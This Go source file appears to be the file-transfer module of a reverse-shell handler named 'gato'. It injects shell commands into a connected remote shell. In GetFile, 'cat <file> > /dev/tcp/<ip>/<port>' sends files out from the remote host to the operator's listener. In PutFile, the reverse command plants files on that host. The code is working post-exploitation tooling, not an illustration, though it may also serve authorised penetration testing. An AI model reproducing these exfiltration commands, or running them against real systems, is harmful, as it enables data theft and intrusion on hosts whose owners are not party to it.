package transfer

import (
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"time"

	"github.com/0xMoonrise/gato/internal/config"
)

type Transfer struct {
	c *config.Config
}

func NewTransfer(c *config.Config) *Transfer {
	return &Transfer{
		c: c,
	}
}

func (t *Transfer) GetFile(remoteFile string, conn net.Conn) {
	if localIP == "" {
		t.c.Log.FWarning(os.Stderr, "No IP configured")
		return
	}

	addr := net.JoinHostPort(localIP, t.c.Transfer.PortStart)
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		t.c.Log.FError(os.Stderr, err.Error())
		return
	}

	defer ln.Close()

	port := ln.Addr().(*net.TCPAddr).Port
	localFile := filepath.Base(remoteFile)

	cmd := fmt.Sprintf("cat %s > /dev/tcp/%s/%d\n", remoteFile, localIP, port)
	conn.Write([]byte(cmd))

	t.c.Log.FInfof(os.Stdout, "Downloading %s...\r", remoteFile)
	ln.(*net.TCPListener).SetDeadline(time.Now().Add(time.Duration(t.c.Transfer.Timeout) * time.Second))
	tempConn, err := ln.Accept()
	if err != nil {
		t.c.Log.FWarning(os.Stderr, "Timeout")
		return
	}
	defer tempConn.Close()

	file, _ := os.Create(localFile)
	defer file.Close()

	written := copyWithProgress(file, tempConn, 0, "Downloading")
	t.c.Log.FInfof(os.Stdout, "Downloaded: %s (%d bytes)\r", localFile, written)
}

func (t *Transfer) PutFile(localFile string, conn net.Conn) {
	if localIP == "" {
		t.c.Log.FWarning(os.Stderr, "No IP configured\r")
		return
	}

	file, err := os.Open(localFile)
	if err != nil {
		t.c.Log.FWarningf(os.Stderr, "Error opening file: %v\r", err)
		return
	}

	defer file.Close()

	stat, err := file.Stat()
	if err != nil {
		return
	}

	ln, err := net.Listen("tcp", fmt.Sprintf("%s:0", localIP))
	if err != nil {
		t.c.Log.FWarningf(os.Stderr, "%v", err)
		return
	}
	defer ln.Close()

	port := ln.Addr().(*net.TCPAddr).Port
	remoteFile := filepath.Base(localFile)

	cmd := fmt.Sprintf("cat < /dev/tcp/%s/%d > %s\n", localIP, port, remoteFile)
	conn.Write([]byte(cmd))

	t.c.Log.FInfof(os.Stderr, "Uploading %s (%d bytes)...\r", localFile, stat.Size())

	ln.(*net.TCPListener).SetDeadline(time.Now().Add(5 * time.Second))
	tempConn, err := ln.Accept()
	if err != nil {
		t.c.Log.FWarning(os.Stderr, "Remote host didn't connect back\r")
		return
	}
	defer tempConn.Close()

	_ = copyWithProgress(tempConn, file, stat.Size(), "Uploading\r")

	if tcpConn, ok := tempConn.(*net.TCPConn); ok {
		tcpConn.CloseWrite()
	}

	t.c.Log.FInfof(os.Stdout, "Successfully uploaded: %s\r", remoteFile)
}

func copyWithProgress(dst io.Writer, src io.Reader, total int64, label string) int64 {
	buf := make([]byte, 32*1024)
	var written int64
	lastUpdate := time.Now()

	for {
		n, err := src.Read(buf)
		if n > 0 {
			dst.Write(buf[:n])
			written += int64(n)

			if time.Since(lastUpdate) > 100*time.Millisecond {
				if total > 0 {
					pct := float64(written) / float64(total) * 100

					fmt.Fprintf(os.Stderr, "\r%s: %.0f%% (%s/%s)",
						label, pct, formatSize(written), formatSize(total))
				} else {
					fmt.Fprintf(os.Stderr, "\r%s: %s", label, formatSize(written))
				}
				lastUpdate = time.Now()
			}
		}
		if err != nil {
			break
		}
	}
	fmt.Fprintf(os.Stderr, "\r\x1b[K")
	return written
}

func formatSize(bytes int64) string {
	const unit = 1024
	if bytes < unit {
		return fmt.Sprintf("%d B", bytes)
	}
	div, exp := int64(unit), 0
	for n := bytes / unit; n >= unit; n /= unit {
		div *= unit
		exp++
	}
	return fmt.Sprintf("%.1f %cB", float64(bytes)/float64(div), "KMGTPE"[exp])
}
